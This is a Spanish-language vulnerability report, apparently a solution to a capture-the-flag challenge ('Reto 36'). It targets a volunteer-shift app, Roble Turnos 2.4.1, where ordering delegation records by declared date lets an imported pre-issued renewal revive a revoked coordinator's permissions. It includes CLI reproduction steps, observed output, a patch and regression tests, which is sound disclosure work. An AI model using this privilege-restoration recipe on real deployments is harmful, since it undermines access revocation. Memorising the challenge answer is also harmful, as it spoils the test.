# Reto 36 — Turnos y delegaciones: Roble Turnos (2.4.1)

**Resumen**

En Roble Turnos 2.4.1, `roble/delegaciones.py:reconstruir` (línea 74) reconstruye el estado de las delegaciones aplicando las actas ordenadas por `clave_cronologica` (`(fecha_declarada, secuencia_servidor)`, `roble/actas.py:244-246`) en lugar de por el orden de radicación del servidor (`secuencia_servidor`, `roble/actas.py:254-256`). La documentación (`docs/actas.md`, sección «Las dos fechas de un acta») establece que cuando dos actas tocan la misma delegación **prevalece la de consecutivo mayor**, y `docs/delegaciones.md` («Renovaciones preemitidas») añade que **la revocación deja sin efecto las renovaciones de esa delegación radicadas antes que ella**.

Como las renovaciones preemitidas se radican antes de la revocación pero llevan una `fecha_declarada` posterior (la fecha desde la que rigen), al incorporarlas después como antecedente quedan ordenadas **después** de la revocación y la reviven. La revocación de una delegación deja de ser definitiva: cualquier integrante de la organización puede importar el paquete de la renovación preemitida (o un paquete exportado que la contenga) y recuperar la coordinación para el delegado revocado, que vuelve a poder publicar turnos y asignar voluntarios en el frente.

La vulnerabilidad se reproduce con los datos de demostración sin fabricar ni editar actas: basta `importar --usuario sara muestras/antecedentes/radicado-000005.json` sobre un almacén recién iniciado. Tras ello, `DLG-MB-0032` (revocada por `ACTA-MB-0036`, consecutivo 8) pasa de `revocada` a `activa`, y `tomas` recupera la coordinación de `comedor-comunitario` y logra publicar el turno `TUR-MB-0040` (consecutivo 13) y asignar a `lina` (`ACTA-MB-0041`, consecutivo 14), operaciones que antes le eran rechazadas con código 3.

**Pasos para reproducir**

Entorno: Python 3.10+ (probado con `python3`), sin red, desde la carpeta `roble-turnos/` extraída de `s09-jugador.zip`. Todo se ejecuta en un directorio temporal. No se edita el libro de radicación ni las bitácoras ni se fabrican actas; solo se usan la semilla y los antecedentes entregados y operaciones legítimas de la CLI.

```bash
cd roble-turnos
T="$(mktemp -d)"

# 1) Almacén nuevo con la semilla (fecha de trabajo 2026-12-10)
python3 -m roble iniciar --almacen "$T/almacen"

# 2) Estado inicial: DLG-MB-0032 está revocada por ACTA-MB-0036 (consecutivo 8)
python3 -m roble delegaciones --almacen "$T/almacen" --usuario ines
python3 -m roble permisos     --almacen "$T/almacen" --usuario tomas

# 3) Control: tomas NO puede publicar turnos en el comedor
python3 -m roble publicar-turno --almacen "$T/almacen" --usuario tomas \
  --frente comedor-comunitario --dia 2026-12-15 --franja 07:00-11:00 --cupos 4
echo "exit=$?"

# 4) Cualquier integrante importa el antecedente radicado 5 (renovación preemitida)
python3 -m roble importar --almacen "$T/almacen" --usuario sara \
  muestras/antecedentes/radicado-000005.json

# 5) La delegación revocada vuelve a estar activa
python3 -m roble delegaciones --almacen "$T/almacen" --usuario ines
python3 -m roble permisos     --almacen "$T/almacen" --usuario tomas
python3 -m roble estado       --almacen "$T/almacen" --usuario ines

# 6) Explotación: tomas publica un turno y asigna a una voluntaria
python3 -m roble publicar-turno --almacen "$T/almacen" --usuario tomas \
  --frente comedor-comunitario --dia 2026-12-15 --franja 07:00-11:00 --cupos 4 ; echo "exit=$?"
python3 -m roble asignar --almacen "$T/almacen" --usuario tomas \
  --turno TUR-MB-0040 --voluntario lina ; echo "exit=$?"

# 7) La bitácora sigue cuadrando con el libro (el fallo es semántico, no de integridad)
python3 -m roble verificar --almacen "$T/almacen"

rm -rf "$T"
```

Salida real observada (recortada a lo relevante):

```
--- ANTES delegaciones
Delegaciones de red-mirlablanca:
  DLG-MB-0031  activa    lina      acompanamiento-mayores    desde 2026-09-20  (última acta ACTA-MB-0031)
  DLG-MB-0032  revocada  tomas     comedor-comunitario       desde 2026-10-05  (última acta ACTA-MB-0036)
  DLG-MB-0037  activa    julian    comedor-comunitario       desde 2026-12-01  (última acta ACTA-MB-0037)

--- ANTES permisos tomas
tomas · Tomás · voluntariado en red-mirlablanca (Red Voluntaria Mirlablanca)
  ...
  Coordina: ningún frente

=== CONTROL: tomas publicar antes de importar
roble: sin permiso: tomas (voluntariado) no puede publicar turnos en comedor-comunitario
exit=3

=== importar 000005
Incorporadas 1 acta(s) a la bitácora de red-mirlablanca:
  ACTA-MB-0034  consecutivo 5  delegacion.otorgada  DLG-MB-0032 → tomas (comedor-comunitario)

--- DESPUES delegaciones
Delegaciones de red-mirlablanca:
  DLG-MB-0031  activa    lina      acompanamiento-mayores    desde 2026-09-20  (última acta ACTA-MB-0031)
  DLG-MB-0032  activa    tomas     comedor-comunitario       desde 2026-12-07  (última acta ACTA-MB-0034)
  DLG-MB-0037  activa    julian    comedor-comunitario       desde 2026-12-01  (última acta ACTA-MB-0037)

--- DESPUES permisos tomas
  Coordina (publicar turnos y asignar voluntarios): comedor-comunitario (DLG-MB-0032, desde 2026-12-07)

=== EXPLOIT: tomas publicar despues de importar
Radicada ACTA-MB-0040 con el consecutivo 13 e incorporada: turno.publicado TUR-MB-0040 comedor-comunitario 2026-12-15 07:00-11:00 (4 cupos)
exit=0

=== tomas asignar a lina
Radicada ACTA-MB-0041 con el consecutivo 14 e incorporada: turno.asignado TUR-MB-0040 ← lina
exit=0

--- estado
Coordinación por frente:
  comedor-comunitario     tomas (DLG-MB-0032), julian (DLG-MB-0037)

--- verificar
Libro de radicación: 12 consecutivos (1–12)
  red-mirlablanca: 8 actas incorporadas; radicadas sin incorporar: 6
Todas las actas incorporadas coinciden con el libro de radicación.
```

Datos exactos de las actas implicadas (ya radicadas, sin modificar):

- `ACTA-MB-0034`, `secuencia_servidor: 5`, `radicada_en: 2026-10-20`, `fecha_declarada: 2026-12-07`, `tipo: delegacion.otorgada`, `datos.delegacion: DLG-MB-0032`, `delegado: tomas`, `frente: comedor-comunitario` (paquete `muestras/antecedentes/radicado-000005.json`).
- `ACTA-MB-0036`, `secuencia_servidor: 8`, `radicada_en: 2026-11-28`, `fecha_declarada: 2026-12-01`, `tipo: delegacion.revocada`, `datos.delegacion: DLG-MB-0032`.
- `ACTA-MB-0037`, `secuencia_servidor: 9`, `fecha_declarada: 2026-12-01`, `tipo: delegacion.otorgada`, `delegado: julian`, `frente: comedor-comunitario`.

Control negativo 1 (mismo flujo, otro antecedente):

```bash
T="$(mktemp -d)"
python3 -m roble iniciar --almacen "$T/almacen" >/dev/null
python3 -m roble importar --almacen "$T/almacen" --usuario sara muestras/antecedentes/radicado-000006.json
python3 -m roble delegaciones --almacen "$T/almacen" --usuario ines
python3 -m roble permisos --almacen "$T/almacen" --usuario tomas | tail -1
rm -rf "$T"
```

Resultado: `radicado-000006.json` es la jornada `ACTA-MB-0035` (consecutivo 6, sin efecto sobre delegaciones). Tras importarla, `DLG-MB-0032` sigue `revocada` y `tomas` sigue con `Coordina: ningún frente`. Esto confirma que el efecto no proviene de importar un antecedente en sí, sino de ordenar por `fecha_declarada` una renuevación de delegación.

Control negativo 2 (sin importar nada): el estado inicial de la semilla muestra `DLG-MB-0032` en `revocada` (paso 2), y el intento de `publicar-turno` de `tomas` termina con código 3.

Variante general del abuso (sin depender de la muestra): la dirección crea una renovación preemitida activa con `renovar --entregar`; luego revoca la delegación con `revocar`. Cualquier integrante que conserve el paquete de la renovación (o un `exportar` previo que la contenga) lo importa después y la delegación revocada vuelve a quedar activa. El mismo orden erróneo se aplica a cualquier organización, no solo a `red-mirlablanca`.

**Impacto**

- **Revocación no definitiva (el requisito central incumplido).** «Una coordinación revocada es una coordinación revocada»: con este fallo, cualquier integrante —incluido el propio coordinador revocado— puede restaurar la coordinación revocada incorporando un antecedente previamente radicado. El control de acceso se debilita sin tocar el libro de radicación ni las bitácoras, y `verificar` sigue reportando todo consistente.
- **Recuperación de privilegios de coordinación.** Un usuario con rol base `voluntariado` cuyo delegación fue revocada recupera la capacidad de `publicar_turno` y `asignar_voluntario` sobre el frente (demostrado: `tomas` publica `TUR-MB-0040` y asigna a `lina` en `ACTA-MB-0041`). Puede crear turnos fraudulentos/duplicados, llenar cupos con voluntarios arbitrarios y alterar la operación de la organización.
- **Confusión de autoridad en un mismo frente.** El frente `comedor-comunitario` queda con dos coordinaciones activas simultáneas (`DLG-MB-0032` de `tomas` y `DLG-MB-0037` de `julian`), rompiendo la invariante «un frente tiene una sola coordinación activa» (`docs/delegaciones.md`, versión 2.3.2) y la trazabilidad de quién responde por los turnos.
- **Alcance multi-organización.** Afecta a todas las organizaciones del servicio que usen renovaciones preemitidas y antecedentes, que según el enunciado son el caso normal de diciembre/vacaciones y de jornadas sin señal. La explotación no requiere acceso al servidor ni credenciales distintas de una sesión legítima de integrante, y no deja rastro de manipulación de datos: las actas son auténticas y su huella coincide.

**Remediación sugerida**

Causa raíz: `roble/delegaciones.py:74` ordena por `clave_cronologica` (fecha declarada) en lugar del orden de radicación. El orden de las actas para reconstruir **delegaciones y permisos** debe ser siempre el del servidor (`secuencia_servidor`), como ya ocurre en `turnos.reconstruir_turnos` (`roble/turnos.py:27`, `orden_de_radicacion`) y en `operaciones.exportar` (`roble/operaciones.py:171`). `clave_cronologica` debe quedar reservada a la vista histórica `cronologia` (`roble/cli.py:c_cronologia` / `roble/actas.py:cronologia`), que es solo de consulta.

Cambio mínimo en `roble/delegaciones.py`:

```python
-from .actas import clave_cronologica
+from .actas import orden_de_radicacion
...
-    # La bitácora guarda las actas en el orden en que se incorporaron, y los antecedentes (jornadas de campo,
-    # renovaciones preemitidas) llegan tarde: antes de aplicarlas se ponen en orden cronológico.
-    for acta in sorted(actas, key=clave_cronologica):
+    # Las actas se aplican en el orden de radicación del servidor (docs/actas.md): entre dos actas que tocan
+    # la misma delegación prevalece la de consecutivo mayor, sin importar su fecha declarada ni cuándo se importen.
+    for acta in orden_de_radicacion(actas):
         _aplicar(delegaciones, acta)
```

Validación de la remediación (comprobada en copia temporal del repositorio):

1. Con el parche aplicado sobre la misma reproducción, tras importar `radicado-000005.json`:
   - `DLG-MB-0032  revocada  tomas ... (última acta ACTA-MB-0036)`.
   - `permisos tomas` → `Coordina: ningún frente`.
   - `publicar-turno` de `tomas` → `roble: sin permiso: tomas (voluntariado) no puede publicar turnos en comedor-comunitario` (código 3).
   - La suite del equipo sigue pasando: `Ran 69 tests ... OK`.
2. Añadir pruebas de regresión a `tests/test_delegaciones.py` y `tests/test_importador.py` para fijar la invariante. Ejemplos:

```python
# tests/test_delegaciones.py (dentro de Reconstruccion)
def test_renovacion_preemitida_no_revive_delegacion_revocada(self):
    # Renovación radicada antes (secuencia 20) con fecha posterior a la revocación (secuencia 21).
    actas = [
        otorgada("ACTA-MB-0050", "2026-10-05", 19, "DLG-MB-0050"),
        otorgada("ACTA-MB-0051", "2027-01-11", 20, "DLG-MB-0050", radicada_en="2026-10-20"),
        revocada("ACTA-MB-0052", "2026-12-01", 21, "DLG-MB-0050", radicada_en="2026-11-28"),
    ]
    for orden in itertools.permutations(actas):
        p = reconstruir(MB, orden)
        self.assertEqual(p.delegacion("DLG-MB-0050").estado, REVOCADA)
        self.assertFalse(p.coordina("lina", "brigada-quebradas"))
```

```python
# tests/test_importador.py (dentro de Importar)
def test_importar_renovacion_preemitida_no_revive_revocada(self):
    antes = reconstruir(MB, self.alm.actas(MB)).delegacion("DLG-MB-0032")
    self.assertEqual(antes.estado, "revocada")
    importar(self.alm, "sara", ANTECEDENTES / "radicado-000005.json")
    despues = reconstruir(MB, self.alm.actas(MB)).delegacion("DLG-MB-0032")
    self.assertEqual(despues.estado, "revocada")
    self.assertEqual(reconstruir(MB, self.alm.actas(MB)).coordinacion_de("comedor-comunitario")[0].delegado, "julian")
```

Pruebas de regresión adicionales recomendadas: (a) la prueba de permiso negativo que valida que `tomas` no publica tras importar `000005`; (b) prueba de que `renovar --entregar` + `revocar` + `importar` deja la delegación `revocada`; (c) prueba de que dos actas con la misma fecha declarada siguen desempatando por consecutivo (ya existe `test_cambio_de_coordinacion_el_mismo_dia`). Como defensa en profundidad, `importar` podría rechazar o marcar renovaciones cuya acta de revocación con mayor `secuencia_servidor` ya esté incorporada, pero la corrección del orden es suficiente y elimina la causa raíz.

**Referencias**

- `roble/delegaciones.py:65-76` (`reconstruir`, línea 74: `sorted(actas, key=clave_cronologica)`).
- `roble/actas.py:244-256` (`clave_cronologica` vs. `orden_de_radicacion`).
- `roble/importador.py:17-47` (importación de antecedentes por cualquier integrante, sin revalidar el efecto semántico).
- `roble/turnos.py:24-35` y `roble/operaciones.py:171` (uso correcto de `orden_de_radicacion`).
- `docs/actas.md` («Las dos fechas de un acta»: prevalece el consecutivo mayor).
- `docs/delegaciones.md` («Renovaciones preemitidas»: la revocación deja sin efecto las renovaciones radicadas antes que ella).
- `CAMBIOS.md` 2.4.1 («Las delegaciones ya no dependen del orden en que se incorporan las actas a la bitácora: se ordenan antes de aplicarlas»).
- Muestras: `muestras/antecedentes/radicado-000005.json`, `muestras/semilla/servidor/radicacion.jsonl`, `muestras/semilla/bitacoras/red-mirlablanca.jsonl`.
